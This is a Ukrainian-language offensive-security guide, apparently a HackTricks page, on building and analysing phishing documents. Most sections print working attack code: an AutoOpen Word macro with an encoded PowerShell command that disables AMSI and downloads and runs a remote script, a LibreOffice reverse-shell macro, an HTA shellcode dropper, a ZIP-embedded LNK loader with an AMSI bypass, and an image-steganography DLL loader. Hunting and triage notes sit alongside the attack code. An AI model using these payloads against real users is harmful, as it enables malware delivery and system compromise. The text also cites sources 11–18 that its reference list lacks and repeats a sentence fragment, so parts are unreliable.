# <span class="translation-source-anchor" id="phishing-files--documents"></span>Фішингові файли й документи

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Документи Office

Microsoft Word перевіряє дані файлу перед його відкриттям. Перевірка даних виконується шляхом ідентифікації структури даних відповідно до стандарту OfficeOpenXML. Якщо під час ідентифікації структури даних виникає помилка, файл, що аналізується, не відкриється.

Зазвичай файли Word із макросами мають розширення `.docm`. Однак розширення файлу можна змінити, перейменувавши його, і водночас зберегти можливість виконання макросів.\
Наприклад, формат RTF за задумом не підтримує макроси, але файл DOCM, перейменований на RTF, оброблятиметься Microsoft Word і зможе виконувати макроси.\
Ті самі внутрішні механізми й принципи роботи застосовуються до всіх програм пакета Microsoft Office (Excel, PowerPoint тощо).

Скористайтеся наведеною нижче командою, щоб перевірити, які розширення виконуватимуться деякими програмами Office:

```bash
assoc | findstr /i "word excel powerp"
```

Файли DOCX, що посилаються на віддалений шаблон (Файл – Параметри – Надбудови – Керування: Шаблони – Перейти), який містить макроси, також можуть «виконувати» макроси.

### <span class="translation-source-anchor" id="external-image-load"></span>Завантаження зовнішнього зображення

Перейдіть до: _Вставлення --> Експрес-блоки --> Поле_\
_**Категорії**: Посилання та перехресні посилання, **Назви полів**: includePicture, і **Ім’я файлу або URL-адреса**:_ http://<ip>/whatever

![Документи Office — завантаження зовнішнього зображення: перейдіть до: Вставлення -- Експрес-блоки -- Поле](<../../images/image (155).png>)

Щоб проаналізувати отриманий документ, а не створювати його, див. [Аналіз макросів VBA: непотрібний код і UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Бекдор у макросах

За допомогою макросів можна виконувати довільний код із документа.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Функції автозавантаження

Що частіше вони використовуються, то ймовірніше, що антивірус їх виявить.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Приклади коду макросів

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` із фрагментами корисного навантаження в клітинках

Макрос `.xlsm` може зберігати закодований виконуваний файл у клітинках аркуша, а не у вихідному коді VBA. У наведеному прикладі `Workbook_Open` викликає процедуру, яка об’єднує дані Base64, починаючи з `Sheets("Sheet 1").Range("D11")` і рухаючись униз до порожньої клітинки, декодує їх, записує файл у `%ProgramData%` і запускає його. Щоб макрос запустився, його потрібно ввімкнути або дозволити автоматичний запуск; у фрагменті показано лише відновлення даних із клітинок, а не допоміжні засоби декодування та запису файлу.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

Згадана процедура записує файл і запускає його лише тоді, коли `Dir(payload) = ""`. Якщо цей шлях уже існує, під час наступних відкриттів вона пропускає обидві дії.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Видалення метаданих вручну

Перейдіть до розділу **Файл > Відомості > Перевірити документ > Перевірити документ**, щоб відкрити інспектор документів. Натисніть **Перевірити** , а потім **Видалити все** поруч із пунктом **Властивості документа та особисті відомості**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Розширення DOC

Після завершення розкрийте список **Тип файлу** і змініть формат із **`.docx`** на **Word 97–2003 `.doc`**.\
Зробіть це, оскільки ви **не можете зберігати макроси у файлі `.docx`** , а розширення макросумісних файлів **`.docm`** має **погану репутацію** **** (наприклад, на значку мініатюри є величезний знак `!`, а деякі вебшлюзи та поштові шлюзи повністю блокують такі файли). Тому це **застаріле розширення `.doc` є найкращим компромісом**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Генератори шкідливих макросів

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Генератор макросів Mythic**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>Макроси автозапуску LibreOffice ODT (Basic)

Документи LibreOffice Writer можуть містити макроси Basic і запускати їх автоматично під час відкриття файлу, прив’язавши макрос до події **Відкрити документ** (Знаряддя → Налаштувати → Події → Відкрити документ → Макрос…).<sup>[[1]](#references)</sup> Простий макрос зворотної оболонки має такий вигляд:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Зверніть увагу на подвоєні лапки (`""`) у рядку — LibreOffice Basic використовує їх для екранування буквальних лапок, тож корисне навантаження, що закінчується на `...==""")`, зберігає збалансованими і внутрішню команду, і аргумент Shell.

Поради щодо доставки:

- Збережіть файл як `.odt` і прив’яжіть макрос до події документа, щоб він запускався відразу після відкриття.
- Надсилаючи листи за допомогою `swaks`, використовуйте `--attach @resume.odt` (символ `@` обов’язковий, щоб як вкладення передавалися байти файлу, а не рядок із його назвою). Це критично важливо під час зловживання SMTP-серверами, які приймають довільних одержувачів `RCPT TO` без перевірки.

## <span class="translation-source-anchor" id="hta-files"></span>Файли HTA

HTA — це програма Windows, яка **поєднує HTML і мови сценаріїв (наприклад, VBScript і JScript)**. Вона створює інтерфейс користувача та виконується як програма з «повною довірою», без обмежень моделі безпеки браузера.

HTA запускається за допомогою **`mshta.exe`**, який зазвичай **встановлюється** разом з **Internet Explorer**, через що **`mshta` залежить від IE**. Отже, якщо його видалити, HTA-файли не зможуть запускатися.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Підроблені картки вкладень у HTML-листах

HTML-лист може імітувати вбудовану картку попереднього перегляду вкладення поштового сервісу, не додаючи справжнього вкладення. Talos виявила картку Gmail, відтворену з чотирьох вбудованих MIME-частин PNG, закодованих у Base64. Увесь візуальний елемент був обгорнутий одним посиланням, а значення одержувача в `?m=<target-id>` давало змогу відстежувати кожного одержувача окремо. Посилання починалося з `//`, а не з `http://` чи `https://`; браузери обробляють таку форму без зазначення протоколу, але засоби вилучення URL-адрес, які шукають лише повністю кваліфіковані URL-адреси, можуть її пропустити.<sup>[[11]](#references)</sup>

Під час аналізу перевіряйте необроблені MIME-дані, а не довіряйте відображеному списку вкладень. Відновіть, як вбудовані частини зображення формують візуальну картку, визначте посилання, що її охоплює, і нормалізуйте значення `href` без зазначення протоколу, перш ніж вилучати URL-адреси.<sup>[[11]](#references)</sup>

Про підроблення відправника в конверті/заголовку та перевірку узгодження DMARC дивіться в матеріалі [Заходи протидії підробленню пошти через SMTP](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Примусова автентифікація NTLM

Є кілька способів **«віддалено» примусити автентифікацію NTLM**. Наприклад, можна додати до електронних листів або HTML-коду, до якого матиме доступ користувач, **невидимі зображення** (навіть через HTTP MitM?). Або надіслати жертві **адресу файлів** , які **ініціюють** **автентифікацію** лише під час **відкриття папки.**

**Ознайомтеся з цими та іншими ідеями на таких сторінках:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Ретрансляція NTLM

Не забувайте: можна не лише викрасти хеш або облікові дані автентифікації, а й **виконувати атаки з ретрансляцією NTLM**:

- [**Атаки з ретрансляцією NTLM**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (ретрансляція NTLM для отримання сертифікатів)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>Локальне виконання команд через LNK і `ftp.exe`

Ярлик може запускати `ftp.exe -s:icon.ico` із текстовим файлом команд, замаскованим під файл зображення.<sup>[[12]](#references)</sup> Опція `-s:` зчитує локальні команди FTP; у Windows 8 і пізніших версіях цей файл має бути закодований у UTF-8.<sup>[[13]](#references)</sup> Рядок, що починається з `!`, виконує локальну команду через `cmd /c`, не надсилаючи її на FTP-сервер. Для цього способу локального виконання FTP-з’єднання не потрібне.<sup>[[14]](#references)</sup> У описаному ланцюжку сценарій FTP звертався до другого файла команд. Важливий увесь рядок із `!`: сама команда `!more res.ico` лише відображає файл, а конвеєрна передача до `cmd` виконує його вміст.<sup>[[12]](#references)[[14]](#references)</sup>

У тому самому ланцюжку використовувалося завдання, що періодично перечитувало доступний для запису файл команд, замість встановлення нового виконуваного файла під час кожного оновлення. Дію завдання було налаштовано так:`conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd` у файлі містилася команда, яка під час запуску отримувала інструкції. У спорідненому варіанті перед запланованим запуском завантажувався новий файл команд. На момент запуску завдання файл має існувати й бути доступним для читання; `conhost` не надає завданню вищих привілеїв, ніж передбачено налаштованим маркером користувача.<sup>[[12]](#references)</sup> Докладніше про механіку завдань див. у розділі [виконання за допомогою запланованого завдання](../../windows-hardening/lateral-movement/atexec.md).

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Ярлик у VHDX із прихованим MSI та документом-приманкою

Підключений VHDX може показувати видимий LNK, приховуючи в тому самому томі MSI та таблицю-приманку. У описаному ланцюжку LNK запускав `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. Роздільник `&` відкриває документ-приманку, навіть якщо команда інсталятора завершується помилкою; відкриття документа не доводить успішність інсталяції. Це варіант доставки для [виконання користувацької дії MSI](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), а не самостійне підвищення привілеїв через MSI.<sup>[[12]](#references)</sup>

Для цього MSI значення `CustomAction.Type` **194** поєднує EXE, збережений у таблиці `Binary` (**2**), із прапорцями ігнорування коду повернення (**64**) та асинхронного виконання (**128**). Поєднання **64 + 128** означає, що Windows Installer не чекає завершення роботи EXE; сам по собі прапорець 128 змушував би чекати до кінця послідовності.<sup>[[15]](#references)[[16]](#references)</sup> Перш ніж приписувати виконання цьому вбудованому EXE, перевірте значення `Source` дії у таблиці `Binary` та її розташування в `InstallExecuteSequence`. цьому вбудованому EXE.<sup>[[12]](#references)[[15]](#references)</sup> [Віддалений MSI можна доставити через шлях UNC WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), але це інша точка входу.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>Завантажувачі LNK + ZIP із вбудованими корисними навантаженнями (безфайловий ланцюжок)

Особливо ефективні кампанії розповсюджують ZIP-архів із двома легітимними документами-приманками (PDF/DOCX) і шкідливим файлом .lnk. Уся хитрість у тому, що власне завантажувач PowerShell зберігається в необроблених байтах ZIP-архіву після унікального маркера, а файл .lnk вирізає його звідти й запускає повністю в пам’яті.<sup>[[2]](#references)</sup>

Типовий алгоритм, реалізований в однорядковій команді PowerShell у файлі .lnk:

1) Знайти вихідний ZIP-архів у типових розташуваннях: на робочому столі, у папках «Завантаження» та «Документи», у %TEMP%, %ProgramData% і в батьківській папці поточного робочого каталогу.
2) Прочитати байти ZIP-архіву й знайти жорстко заданий маркер (наприклад, xFIQCV). Усе після маркера — це вбудоване корисне навантаження PowerShell.
3) Скопіювати ZIP-архів у %ProgramData%, розпакувати його там і відкрити документ-приманку .docx, щоб усе виглядало правдоподібно.
4) Обійти AMSI для поточного процесу: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Деобфускувати наступний етап (наприклад, видалити всі символи #) і виконати його в пам’яті.

Приклад каркаса PowerShell для вирізання вбудованого етапу й запуску його:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Примітки
- Для доставки часто зловживають субдоменами відомих PaaS-платформ (наприклад, *.herokuapp.com) і можуть фільтрувати видачу корисного навантаження (надсилати нешкідливі ZIP-архіви залежно від IP-адреси/UA).
- Наступний етап часто розшифровує шел-код у форматі base64/XOR і виконує його за допомогою Reflection.Emit + VirtualAlloc, щоб звести до мінімуму сліди на диску.

Механізм закріплення, який використовується в тому самому ланцюжку
- Перехоплення COM TypeLib елемента керування Microsoft Web Browser, щоб IE/Explorer або будь-яка програма, що його вбудовує, автоматично повторно запускала корисне навантаження.<sup>[[2]](#references)[[4]](#references)</sup> Докладний опис і готові до використання команди наведено тут:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- ZIP-файли, до даних архіву яких додано рядок-маркер ASCII (наприклад, xFIQCV).
- Файл .lnk, що перебирає батьківські папки та папки користувача, щоб знайти ZIP-архів, і відкриває документ-приманку.
- Втручання в AMSI за допомогою `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Тривалі робочі листування, що завершуються посиланнями на довірені домени PaaS-платформ.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>Спершу приманка у файлі LNK → закріплення через заплановане завдання → завантаження збоку довіреної CPL-бібліотеки

Ще один повторюваний шаблон — це **файл `.lnk`, що видає себе за документ** і відразу відкриває нешкідливу приманку, тоді як у фоновому режимі готує справжній ланцюжок атаки.<sup>[[3]](#references)</sup>

Спостережуваний алгоритм:
1. Ярлик **маскується під PDF** і використовує `conhost.exe` або подібний процес-проксі для запуску обфускованого завантажувача PowerShell.
2. Команда PowerShell розбиває очевидні токени (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`), тому примітивні засоби виявлення, які шукають `iwr`, `gci`, `ren`, `cpi` або `schtasks`, не розпізнають цю команду.
3. Спочатку стейджер завантажує **документ-приманку**, відкриває його для жертви, а потім у фоновому режимі відновлює шкідливі файли.
4. Корисне навантаження можуть зберігати з **непримітними розширеннями** , а потім перейменовувати, видаляючи зайві символи, щоб відтермінувати появу очевидних артефактів `.exe` / `.cpl`.
5. Закріплення в системі забезпечується за допомогою **запланованого завдання, що запускається щохвилини** і запускає довірений виконуваний файл хоста зі шляху, доступного для запису користувачеві.

Мінімальні ознаки для пошуку цього шаблону:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Корисно розпізнавати таку структуру проміжного розміщення:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` або `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Чому другий етап непомітний

У прикладі Rapid7 заплановане завдання неодноразово запускало **`Fondue.exe`** з `C:\Users\Public\`. Оскільки поруч було розміщено **`APPWIZ.cpl`** , який експортував **`RunFODW`**, довірений виконуваний файл Microsoft підвантажував CPL атакувальника замість легітимної системної копії.

Потім CPL:
- Зчитує блок **AES-256-CBC** із `C:\Windows\Tasks\editor.dat`
- Розшифровує його за допомогою **Windows CNG / `bcrypt.dll`**
- Виділяє виконувану пам’ять і копіює до неї розшифрований шелкод
- Виконує його опосередковано, передаючи вказівник на шелкод як функцію зворотного виклику для **`EnumUILanguagesW`**

За цим останнім кроком варто стежити окремо: шкідливе програмне забезпечення часто уникає прямого переходу `((void(*)())buf)()`, натомість зловживаючи **легітимним WinAPI, що приймає функцію зворотного виклику** для передавання керування.

Розшифрованим корисним навантаженням у цій кампанії був шелкод **Donut** , який завантажував кінцевий PE-файл повністю в пам’ять і змінював **AMSI/WLDP/ETW** у поточному процесі, перш ніж передати керування. Докладніше про підвантаження збоку та постобробку в пам’яті див.:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Практичні напрямки пошуку:
- `.lnk`, що запускає `powershell.exe` або `conhost.exe`, після чого відкривається видимий документ-приманка.
- Короткочасні завантаження до **`C:\Users\Public\`** із подальшим негайним перейменуванням файлів із безглуздими розширеннями.
- Заплановані завдання з непомітними назвами, як-от `GoogleErrorReport`, що виконуються з **каталогів, доступних для запису користувачеві**.
- Довірені виконувані файли завантажують файли **`.cpl` / `.dll`** з того самого несистемного каталогу.
- Текстові блоки Base64 записуються в **`C:\Windows\Tasks\`** , а потім зчитуються модулем, підвантаженим збоку.

Щоб завантажувати аплети безпосередньо віддалено, а не встановлювати CPL-файли збоку локально, див. [Аплети панелі керування через WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Корисні навантаження, розділені стеганографічними маркерами, у зображеннях (стейджер PowerShell)

У сучасних ланцюжках завантаження використовують обфускований JavaScript/VBS, який декодує та запускає стейджер PowerShell у Base64. Цей стейджер завантажує зображення (часто GIF), що містить закриту звичайним текстом Base64-кодовану DLL .NET між унікальними початковим і кінцевим маркерами. Сценарій шукає ці роздільники (приклади, виявлені в реальних випадках: «<<sudo_png>> … <<sudo_odt>>>»), витягує текст між ними, декодує його з Base64 у байти, завантажує збірку в пам’ять і викликає відомий метод входу з URL-адресою C2.<sup>[[5]](#references)</sup>

Робочий процес
- Етап 1: Архівований JS/VBS-дропер → декодує вбудований Base64 → запускає підготовчий сценарій PowerShell із параметрами -nop -w hidden -ep bypass.
- Етап 2: Підготовчий сценарій PowerShell → завантажує зображення, вирізає дані Base64, обмежені маркерами, завантажує DLL .NET у пам’ять і викликає її метод (наприклад, VAI), передаючи URL-адресу C2 та параметри.
- Етап 3: Завантажувач отримує кінцеве корисне навантаження й зазвичай впроваджує його за допомогою порожнистого процесу в довірений виконуваний файл (часто MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Докладніше про порожнистий процес і виконання через довірені утиліти-проксі — тут:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Приклад PowerShell для вилучення DLL із зображення та виклику методу .NET у пам’яті:

<details>
<summary>Екстрактор і завантажувач стеганографічного корисного навантаження PowerShell</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Примітки
- Це відповідає техніці ATT&CK T1027.003 (стеганографія/приховування маркерів).<sup>[[6]](#references)</sup> Маркери різняться між кампаніями.
- Перед завантаженням збірки часто обходять AMSI/ETW і деобфускують рядки.
- Пошук загроз: скануйте завантажені зображення на наявність відомих роздільників; виявляйте випадки, коли PowerShell звертається до зображень і відразу декодує блоки Base64.

Див. також інструменти стеганографії та методи вирізання даних:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>JS/VBS-дропери → розгортання PowerShell із Base64

Типовий початковий етап — невеликий, сильно обфускований файл `.js` або `.vbs`, доставлений в архіві. Його єдине призначення — декодувати вбудований рядок Base64 і запустити PowerShell із параметрами `-nop -w hidden -ep bypass`, щоб завантажити наступний етап через HTTPS.<sup>[[5]](#references)</sup>

Схематична логіка (абстрактно):
- Прочитати вміст власного файлу
- Знайти блок Base64 між сторонніми рядками
- Декодувати в ASCII-код PowerShell
- Виконати за допомогою `wscript.exe`/`cscript.exe`, викликавши `powershell.exe`

Ознаки для пошуку
- Архівовані вкладення JS/VBS, що запускають `powershell.exe` із параметрами `-enc`/`FromBase64String` у командному рядку.
- `wscript.exe`, що запускає `powershell.exe -nop -w hidden` зі тимчасових каталогів користувача.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>Документи MSC як контейнери виконання (GrimResource)

Файли Microsoft Management Console (`.msc`) — це XML-визначення консолей, які зазвичай відкриваються за допомогою `mmc.exe`. **GrimResource** зловживає посиланням `StringTable` на ресурс `apds.dll`, що містить застарілий примітив XSS, тож відкриття спеціально створеної консолі користувачем запускає JavaScript усередині `mmc.exe`. У спостережуваних зразках обфускація на основі `transformNode` поєднувалася з **DotNetToJScript** , щоб завантажити корисне навантаження .NET без звичного шляху через макроси Office.<sup>[[9]](#references)</sup>

Для статичного первинного аналізу розглядайте недовірений MSC як текст і **не** відкривайте його подвійним клацанням:<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Важливі ознаки під час аналізу роботи системи: `mmc.exe` завантажує CLR або компоненти сценаріїв, створює мережеві підключення чи запускає `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` або неочікуваний виконуваний файл. Цей формат легітимний, тому під час виявлення слід зіставляти **джерело + підозрілий вміст XML/сценарію + поведінку `mmc.exe`** , а не блокувати всі файли MSC.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF/QR-перенаправлення та вибіркове доставлення корисного навантаження

PDF не обов’язково має містити експлойт, щоб бути корисним. У нещодавніх кампаніях у документі, що здається безпечним, розміщують **QR-код або звичайне посилання** , переводять сеанс браузера за межі засобів контролю пошти та персоналізують адресу призначення, додаючи адресу одержувача. Microsoft задокументувала PDF-файли 2025 року, QR-посилання в яких були унікальними для кожного одержувача та вели до інфраструктури викрадення облікових даних RaccoonO365; у паралельному ланцюжку за IP-адресою та середовищем визначали, чи повертати вибраним відвідувачам шлях до JavaScript/MSI, а сканерам або клієнтам, яким доступ заборонено, — безпечний PDF.<sup>[[10]](#references)</sup>

Під час первинного аналізу перевіряйте обидві дії PDF-файлу та відображені QR-коди. QR-код може бути намальований векторно, а не збережений як зображення, яке можна видобути, тому растеризуйте кожну сторінку та видобувайте вбудовані зображення:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Перевіряйте декодовані адреси призначення та перенаправлення в ізольованій системі аналізу, не проходячи автентифікацію. Корисні ознаки для пошуку: PDF-файли лише з QR-кодом і майже порожнім текстом листа, адреса електронної пошти одержувача в параметрі запиту, кілька перенаправлень через надійні хостинги та різний вміст у відповідь залежно від IP-адреси, геолокації, файлів cookie, джерела переходу або агента користувача. Порівнюйте запити з контрольованими профілями, оскільки один запит із пісочниці може отримати лише приманку.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Файли Windows для викрадення NTLM-хешів

Перегляньте сторінку про **способи викрадення облікових даних NTLM**:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [HTB Job – макрос LibreOffice → вебшел IIS → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – кампанія ZipLine: складна фішингова атака на компанії США](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – зловмисне ПЗ à la Mode: відстеження тактики Dropping Elephant через ланцюжок завантажувачів із китайською тематикою](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Захоплення TypeLib – нова техніка закріплення через COM (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – завантажувач PhantomVAI доставляє різноманітні програми для викрадення даних](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – стеганографія (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – підміна процесу (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – виконання через довірені інструменти розробника: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: консоль керування Microsoft для первинного доступу та ухилення від виявлення](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Блог Microsoft Security – зловмисники використовують податковий сезон для проведення фішингових кампаній на податкову тематику](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
